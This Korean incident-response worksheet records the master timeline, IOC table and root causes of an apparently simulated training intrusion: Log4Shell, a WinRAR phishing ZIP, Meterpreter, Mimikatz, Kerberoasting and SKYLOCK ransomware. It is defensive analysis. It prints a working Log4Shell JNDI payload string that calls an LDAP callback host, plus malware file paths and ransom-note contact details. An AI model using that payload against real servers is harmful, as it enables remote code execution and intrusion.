# 마스터 타임라인 · IOC

> **담당:** R-DFIR (취합) · **입력:** `triage-and-wazuh-logs.md`, `memory-vol3-and-disk-eztools.md`, `integrity-wateringhole.md`, `04-ai/` 초안 · **출력:** 분석 보고서(산출물 5) 침입 경로·타임라인 장
> **상태: 포렌식 A절로 채움 (기준일 2026-12-20).** §3 타임라인과 §4 IOC는 비공개 레포 `skylogis-forensic`의 [`analysis/04-killchain-howto.md`](https://github.com/skylogis-project/skylogis-forensic/blob/824706824849ee53e89225f130279709e6cb89ec/analysis/04-killchain-howto.md#a-확정-킬체인-분석-결과) A절 "확정 킬체인 (분석 결과)"을 옮겼다(커밋 [`8247068`](https://github.com/skylogis-project/skylogis-forensic/commit/824706824849ee53e89225f130279709e6cb89ec), 2026-12-12. 비공개 레포라 접근 권한이 있는 팀원만 열 수 있음. A절이 분석 결과라는 판정은 결정 봇 경유 사용자 확정(2026-12-20)). **미확인으로 남은 것:** §1 시각 기준, §2 세션 안전 점검, 행별 근거 증거 ID(A절은 증거 종류만 적음), 질문 틀 19행 중 A절에 없는 행, IOC 해시·이메일·유출 목적지·최초 관측 시각, §5 근본 원인 확정. 분석 절차·명령어는 [`triage-and-wazuh-logs.md` §2.4](triage-and-wazuh-logs.md#24-분석-절차명령어-문서-skylogis-forensic-2026-12-20-확인).
> 공격 수행(룰 OFF) 후 채운다. 모든 행에 **근거 증거 ID**가 있어야 하며, AI가 제안한 행은 사람이 원본으로 확인한 뒤에만 "확정"으로 바꾼다(ONP-09).

## 1. 시각 기준 기록 (공격 직전)

| 자산 | 측정 UTC | 기준원 | 오프셋 | 측정 명령 |
| --- | --- | --- | --- | --- |
| `skylogis-web-ec2` | | `169.254.169.123` | | `chronyc tracking` |
| `skylogis-gw-ec2` | | `169.254.169.123` | | `chronyc tracking` |
| `SKY-FW01` | | NTP 풀 | | `Status > NTP` |
| `SKY-PC01` | | `SKY-DC01` | | `w32tm /query /status` |
| `SKY-DC01` | | `10.20.30.1` | | `w32tm /stripchart` |
| `SKY-DB01` / `SKY-API01` | | `10.20.30.1` | | `chronyc tracking` |
| `SKY-SIEM01` / `SKY-AI01` | | `10.20.40.1` | | `chronyc tracking` |

## 2. 실습 세션 기록

| 세션 | 날짜 | 룰 상태 | 안전 점검(시작/종료) | 비고 |
| --- | --- | --- | --- | --- |
| S-OFF-1 | 2026-12-14 | OFF | ☐ / ☐ | 1~2단계 |
| S-OFF-2 | 2026-12-15 | OFF | ☐ / ☐ | 3~4단계 |
| S-OFF-3 | 2026-12-16 | OFF | ☐ / ☐ | 5단계 |
| S-ON-1 | 2026-12-22~23 | ON | ☐ / ☐ | 재수행 |

## 3. 마스터 타임라인 (UTC)

```mermaid
flowchart LR
  L["Wazuh 상관분석"] --> N["UTC 정규화<br/>오프셋 보정"]
  M["메모리 · 디스크 분석"] --> N
  I["무결성 분석"] --> N
  AI["AI 타임라인 초안"] --> V{"근거 증거 ID 확인"}
  V -->|확정| N
  V -->|기각| X["환각 사례 기록"]
  N --> T["마스터 타임라인"]
  T --> IOC["IOC 표"]
  T --> RC["근본 원인"]
  RC --> REP["분석 보고서 · 산출물 5"]
```

### 3.1 확정 타임라인 (포렌식 A절)

A절 "마스터 타임라인 (UTC)"을 옮겼다. 시각은 A절의 UTC 표기를 ISO 8601로만 바꿨고, 자산은 A절 사건·근거에 적힌 호스트다. A절 근거 열은 증거 종류(로그·메모리 이름)이므로 근거 증거 ID는 미확인이다. ATT&CK 매핑은 A절에 없다(질문 틀 행의 ATT&CK는 §3.2 참고).

| # | UTC | 자산 | 사건 | 단계 | 근거 (A절 표기) | 근거 증거 ID | 상태 |
| --- | --- | --- | --- | --- | --- | --- | --- |
| T-01 | `2026-12-09T06:01:28Z` | `skylogis-web-ec2` | 포털 `skylogis-portal.jar` 기동 | — | web-ec2 `ps`/service | 미확인 | 확정 (A절) |
| T-02 | `2026-12-10T00:29Z`~`2026-12-10T02:30Z` | `skylogis-web-ec2` (ALB 경유) | 웹 정찰·디렉터리 brute·파트너 로그인·SQLi(`%27`)·IDOR 열거·미끼 ZIP 다운·`curl /api` | 1 | ALB access | 미확인 | 확정 (A절) |
| T-03 | 2026-12-10 "웹 공격 중" (시각 미확인) | `skylogis-web-ec2` | Log4Shell `${jndi:ldap://10.30.10.20:1389/o=reference}` (JVM `trustURLCodebase=true`) | 1 | web-ec2 메모리 | 미확인 | 확정 (A절) |
| T-04 | 2026-12-09~2026-12-10 (시각 미확인) | `SKY-PC01` | 피싱 `12월 결산 제출 문서.zip`(CVE-2023-38831) → Meterpreter + Mimikatz 투하(`Rar$` temp) | 2 | PC01 Defender EVTX | 미확인 | 확정 (A절) |
| T-05 | `2026-12-10T02:46Z`, `2026-12-10T09:16Z`, `2026-12-10T09:49Z` | `SKY-PC01` | `10.30.10.20`(A절 표기 "공격자 Kali")발 PC01 로그온 (Type 7) | 2 | PC01 Security 4624 | 미확인 | 확정 (A절) |
| T-06 | `2026-12-10T08:47:27Z` | `SKY-PC01` | `WinRAR.exe`가 피싱 ZIP 오픈 (`EMP-014`) | 2 | PC01 메모리 (pstree) | 미확인 | 확정 (A절) |
| T-07 | `2026-12-10T09:27:35Z` | `SKY-DC01` | Kerberoasting — `EMP-014`@PC01 → `svc_backup`·`EMP-011` RC4 TGS 요청 | 3 | DC01 Security 4769 | 미확인 | 확정 (A절) |
| T-08 | 미확인 (A절: "오프라인 크랙 후") | `SKY-FS01` | `svc_backup`(Domain Admin)으로 FS01 `Finance` 공유 장악 | 4 | `.SKYLOCK` 파일 소유자 = `svc_backup` | 미확인 | 확정 (A절) |
| T-09 | `2026-12-10T18:48Z` | `SKY-FS01` | SKYLOCK 랜섬웨어 — `Finance` 파일 40개 이상 암호화(A절 표기 AES-256) + 랜섬노트 | 5 | FS01 `originals.tar.gz` | 미확인 | 확정 (A절) |
| T-10 | `2026-12-11T00:16Z`~`2026-12-11T02:05Z` | 미확인 (A절: Windows/Linux) | 증거 수집 (공격 아님) | — | 수집 메타데이터 | 미확인 | 확정 (A절) |

A절 오귀속 방지 메모: `SKY-DC01` 메모리의 `2026-12-10T02:10Z` 대화형 PowerShell(Administrator)은 공격이 아니라 훈련 환경 세팅(DNS 지정, Sysmon 탐지 룰, Wazuh·PowerShell 로깅 설정)이며 블루팀 활동으로 분류한다.

> **문서 간 차이 (확인 필요, 이 문서에서 고치지 않음):**
> - A절은 `10.30.10.20`을 Kali로 적지만, [`hosts-and-network.md`](../00-ssot/hosts-and-network.md)에서 `10.30.10.20`은 `skylogis-c2-ec2`(Kali 도구를 SSH 리버스 터널로 중계, D-32)다.
> - A절 시각 일부(T-02 `00:29Z`~`02:30Z`, T-05 `02:46Z`, T-06 `08:47:27Z`, T-09 `18:48Z`)는 공격 실행 구간 `2026-12-10T09:02Z`~`2026-12-10T09:50Z`([`killchain-overview.md` §5.1](../02-attack/killchain-overview.md#51-2026-12-10-실행-기록-룰-off)) 밖이다. 시간대 표기를 분석 담당에게 확인해야 한다.
> - 4·5단계: A절은 `SKY-FS01` `Finance` 공유 장악·암호화이고, 설계(아래 14·17행, `02-attack/`)는 결산 파일 오염·`SKY-PC01` `.SKYLOCK`이다.
> - 피싱 파일명: A절 `12월 결산 제출 문서.zip`, 설계 `2026년 12월 결산 제출 패키지.zip`([`stage2-phishing-winrar.md`](../02-attack/stage2-phishing-winrar.md)).

### 3.2 분석 질문 틀 대조

설계 단계의 질문 틀 행은 지우지 않고, A절에 대응하는 행만 표시했다. A절에 없는 행은 "미확인"으로 남긴다(삭제하지 않음).

| # | 자산 | 사건 (질문 틀) | ATT&CK (설계) | 단계 | 예상 출처 | A절 대응 |
| --- | --- | --- | --- | --- | --- | --- |
| 1 | `skylogis-web-ec2` | 최초 JNDI 문자열 포함 요청 수신 | T1190 | 1 | Nginx JSON | 일부: T-03 (페이로드는 web-ec2 메모리에서 확인, 수신 시각 미확인) |
| 2 | `skylogis-web-ec2` | `java`가 셸 실행 | T1059.004 | 1 | auditd | 미확인 |
| 3 | `skylogis-web-ec2` | `application.properties` 열람 | T1552.001 | 1 | auditd | 미확인 |
| 4 | `SKY-DB01` | `webapp_user@10.30.20.10` `employees` 조회 | T1213 | 1 | general.log | 미확인 |
| 5 | `SKY-DC01` | `lee.jh@skylogis.co` 발신 위조 메일 수신 | T1566.001 | 2 | hMailServer | 미확인 (A절은 피싱 ZIP만 적음) |
| 6 | `SKY-PC01` | `WinRAR.exe` → `cmd.exe` → `powershell.exe` | T1203 | 2 | Sysmon 1 | 일부: T-06 (`WinRAR.exe` ZIP 오픈). `cmd.exe`·`powershell.exe` 자식 프로세스는 미확인 |
| 7 | `SKY-PC01` | Kali로 아웃바운드 연결 | T1071.001 | 2 | Sysmon 3, Suricata | 미확인 (T-05는 PC01로 들어온 로그온) |
| 8 | `SKY-DC01` | 4662 대량 발생 (SharpHound) | T1087.002 | 3 | Security | 미확인 |
| 9 | `SKY-DC01` | 4769 `0x17` (`EMP-011`, `svc_backup`) | T1558.003 | 3 | Security | T-07 |
| 10 | `SKY-PC01` | `lsass.exe` 접근 | T1003.001 | 3 | Sysmon 10, 메모리 | 미확인 (A절은 Mimikatz 투하 T-04까지) |
| 11 | `SKY-DC01` | 4624 Type 3 NTLM (출발 `10.20.20.10`) | T1550.002 | 3 | Security | 미확인 |
| 12 | `skylogis-web-ec2` | `skylogis_waybill_form.zip` 변경 | T1189 | 4 | FIM, auditd | 미확인 |
| 13 | `skylogis-web-ec2` | 거래처 IP 변조 파일 다운로드 (첫 건) | T1189 | 4 | Nginx, ALB | 미확인 |
| 14 | `\\SKY-FS01\Finance` (D-54) | 결산 파일 오염 | T1565.001 | 4 | FS01 Samba `full_audit`, FIM | 미확인 (A절 T-08은 공유 장악이며 파일 오염은 적지 않음) |
| 15 | `SKY-DB01` | `shipment_recipients` 대량 SELECT | T1005 | 5 | general.log | 미확인 |
| 16 | `SKY-FW01` | 내부 → 외부 대용량 전송 | T1048 | 5 | Suricata, filterlog | 미확인 |
| 17 | `SKY-PC01` | `.SKYLOCK` 대량 이름 변경 시작 | T1486 | 5 | Sysmon 11, `$J` | 일부: T-09 (`.SKYLOCK`은 `SKY-FS01` `Finance`에서 확인, `SKY-PC01`은 A절에 없음) |
| 18 | `SKY-PC01`, `SKY-DC01` | 1102 로그 삭제 | T1070.001 | 5 | Security, Wazuh 사본 | 미확인 |
| 19 | `SKY-PC01` | `$MFT` SI↔FN 불일치 파일 | T1070.006 | 5 | MFTECmd | 미확인 |

## 4. IOC

A절 "확보 IOC"를 옮겼다(출처는 머리말). A절에 해시·최초 관측 시각은 없어 미확인이며, 관련 타임라인 행만 적었다. A절에 계정 비밀번호는 없다.

| # | 유형 | 값 | 최초 관측 UTC | 자산 | 근거 증거 ID | 비고 |
| --- | --- | --- | --- | --- | --- | --- |
| I-01 | 공격자 IP | `112.218.95.58` (A절: 웹 공격 출발지, ALB 경유) | 미확인 (관련 T-02) | ALB | 미확인 | 보고서·발표에서는 마스킹 |
| I-02 | 콜백 주소 | `10.30.10.20:1389` (LDAP, Log4Shell 콜백. A절 표기 "공격자 C2 (Kali)") | 미확인 (관련 T-03) | 웹 EC2 | 미확인 | SSOT상 `skylogis-c2-ec2` (§3.1 차이 참고) |
| I-03 | 문자열 패턴 | `${jndi:ldap://10.30.10.20:1389/o=reference}` | 미확인 (관련 T-03) | 웹 EC2 | 미확인 | |
| I-04 | 이메일 | 미확인 (A절에 없음) | 미확인 | | 미확인 | |
| I-05 | 파일명 | `12월 결산 제출 문서.zip` (CVE-2023-38831) | 미확인 (관련 T-04·T-06) | `SKY-PC01` | 미확인 | 설계 파일명과 다름 (§3.1) |
| I-06 | 해시 | 피싱 ZIP 해시 미확인 (A절에 없음) | 미확인 | | 미확인 | |
| I-07 | 해시 | 변조 `skylogis_waybill_form.zip` 해시 미확인 (A절에 없음) | 미확인 | 웹 EC2 | 미확인 | |
| I-08 | 계정 | `svc_backup`(→ Domain Admin), `EMP-011` (Kerberoasting 표적, RC4 `0x17`) | 미확인 (관련 T-07) | DC | 미확인 | |
| I-09 | 확장자 | `.SKYLOCK` (A절 표기 AES-256) | 미확인 (관련 T-09) | `SKY-FS01` | 미확인 | |
| I-10 | 도구 | `rptOsmlJ.exe` (Trojan:Win64/Meterpreter.E), `qRBCDfCq.exe` (Trojan:Win32/Mikey — mimikatz류), 경로 `C:\Users\EMP-014\AppData\Local\Temp\Rar$DIa*\` | 미확인 (관련 T-04) | `SKY-PC01` | 미확인 | SharpHound 흔적·도구 해시 미확인 |
| I-11 | 네트워크 | 유출 목적지 미확인 (A절에 없음) | 미확인 | `SKY-FW01` | 미확인 | |
| I-12 | 계정 | `SKYLOGIS\EMP-014` (장악 계정, 업무 PC 사용자) | 미확인 (관련 T-06·T-07) | `SKY-PC01` | 미확인 | |
| I-13 | 랜섬노트 | 피해자 ID `SKL-4A7F-91DC-003B` | 미확인 (관련 T-09) | `SKY-FS01` | 미확인 | |
| I-14 | 랜섬노트 | 요구액 3.5 BTC → `bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4` (72h) | 미확인 (관련 T-09) | `SKY-FS01` | 미확인 | |
| I-15 | 랜섬노트 | 연락 `http://skylockqz3g7bvyp4lrejoi5e6mncge3rk7p2wbdqy.onion`, `skylock.decrypt@tutamail.com` | 미확인 (관련 T-09) | `SKY-FS01` | 미확인 | |

보고서·발표에 쓸 때 실제 공인 IP는 마스킹한다(`00-ssot/safety-checklist.md` S-10).

## 5. 근본 원인 (분석 후 확정)

아래 표는 설계 기준이다. A절로 확정한 근본 원인 행은 아직 없다(미확인).

| 층 | 근본 원인 | 근거 사건 # | 성격 | 대응방안 문서 |
| --- | --- | --- | --- | --- |
| 초기 침투 | Log4j 2.14.1 미패치 | 1–2 | 기술(패치) | `secure-coding-and-hardening.md` §1 |
| 자격증명 | 설정파일 평문 DB 계정 | 3 | 설정 | 동일 §1 |
| 클라우드→내부 | 웹 계정의 과도한 DB 권한(`employees`) | 4 | 설정 | 동일 §3 |
| 사회공학 | 내부 발신 위조 허용, 취약 WinRAR | 5–6 | 관리·기술 | 동일 §4 |
| AD 장악 | 퇴사자 계정·서비스 계정 약한 암호·RC4·DA 권한 | 8–11 | 설정·관리 | 동일 §5 |
| 확산 | 웹 계정의 다운로드 폴더 쓰기 권한, 무결성 검증 부재 | 12–14 | 설정 | 동일 §2 |
| 유출·은폐 | 예약작업 평문 credential 보관 · `backup_admin` 과도 권한 (D-39), 로컬 로그 삭제 가능 | 15–19 | 관리 | 동일 §6 |
